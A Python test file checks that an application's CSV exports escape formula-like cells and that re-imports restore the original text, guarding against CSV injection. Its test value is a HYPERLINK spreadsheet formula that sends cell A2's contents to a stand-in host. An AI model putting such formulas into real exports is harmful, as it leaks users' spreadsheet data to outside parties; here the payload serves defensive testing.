"""A text that begins like a formula leaves as a text in every CSV file, and a file exported then imported brings back the same words.

    python -m unittest tests.test_csv_cells -v
"""
import csv
import io
import json
import unittest
import urllib.request

from core.files import csv_cell, csv_text
from tests.server import ServerCase

FORMULA = '=HYPERLINK("http://exemple.invalid/?d="&A2;"Voir la pièce")'


class CsvCells(ServerCase):
    def table(self, path):
        raw = self.admin.opener.open(self.admin.base + path).read().decode("utf-8-sig")
        first = raw.splitlines()[0]
        return raw, list(csv.DictReader(io.StringIO(raw), delimiter=";" if first.count(";") > first.count(",") else ","))

    def test_a_cell_and_back(self):
        for text in (FORMULA, "- une puce", "+1 (514) 555-0100", "@lea", "\tx", "'=déjà protégé", "'-5", "-", "l'eau", "'", "", "-3", "+2,5", "12 %", None, -4, 2.5):
            self.assertEqual(csv_text(csv_cell(text)), text)
        self.assertEqual([csv_cell(v) for v in (FORMULA, "- a", "-3", "-2,5", -4, "l'eau")], ["'" + FORMULA, "'- a", "-3", "-2,5", -4, "l'eau"])

    def test_observations_and_ideas(self):
        self.assertEqual(self.admin("POST", "/api/ui-audit", {"description": FORMULA})[0], 200)
        self.assertIn("'" + FORMULA, [r["Description"] for r in self.table("/api/ui-audit/export.csv")[1]])
        pid = self.space("IDE")
        sid = self.admin("POST", "/api/tools/p/%d/ideation" % pid, {"title": "Séance", "method": "brainstorming"})[1]["session"]["id"]
        self.assertEqual(self.admin("POST", "/api/tools/p/%d/ideation/%d/ideas" % (pid, sid), {"text": FORMULA})[0], 200)
        self.assertEqual([r["Idée"] for r in self.table("/api/tools/p/%d/ideation/%d/export.csv" % (pid, sid))[1]], ["'" + FORMULA])

    def test_tickets_exported_then_imported(self):
        pid = self.space("TIC")
        base = "/api/agile/p/%d" % pid
        self.admin("POST", base + "/init")
        task = next(t for t in self.admin("GET", base + "/meta")[1]["types"] if t["icon_key"] == "task")
        made = self.admin("POST", base + "/issues", {"type_id": task["id"], "title": FORMULA, "description_md": "- premier\n- second"})
        self.assertEqual(made[0], 200, made)
        raw, rows = self.table(base + "/export/tickets")
        self.assertEqual(rows[0]["title"], "'" + FORMULA)
        done = self.admin("POST", base + "/import/tickets", {"csv": raw, "dry_run": False})
        self.assertEqual(done[0], 200, done)
        issue = self.admin("GET", base + "/issues/%d" % made[1]["number"])[1]
        self.assertIn(json.dumps(FORMULA, ensure_ascii=False), json.dumps(issue, ensure_ascii=False))
        self.assertNotIn(json.dumps("'" + FORMULA, ensure_ascii=False), json.dumps(issue, ensure_ascii=False))
        self.assertNotIn("'- premier", json.dumps(issue))

    def test_plan_exported_then_imported(self):
        pid = self.space("PLA")
        base = "/api/exploration/p/%d" % pid
        self.admin("GET", base + "/plan")
        made = self.admin("POST", base + "/tasks", {"code": "T1", "title": FORMULA, "phase": "Étude", "duration_weeks": 2})
        self.assertEqual(made[0], 200, made)
        raw, rows = self.table(base + "/export.csv")
        self.assertTrue(any("'" + FORMULA in r.values() for r in rows), rows)
        request = urllib.request.Request(self.admin.base + base + "/import?dry_run=0", data=("\ufeff" + raw).encode(), method="POST", headers={
            "Content-Type": "application/octet-stream", "X-CSRF-Token": self.admin.csrf, "X-File-Name": "plan.csv"})
        self.admin.opener.open(request).read()
        titles = [t["title"] for t in self.admin("GET", base + "/plan")[1]["tasks"]]
        self.assertIn(FORMULA, titles)
        self.assertNotIn("'" + FORMULA, titles)


if __name__ == "__main__":
    unittest.main()
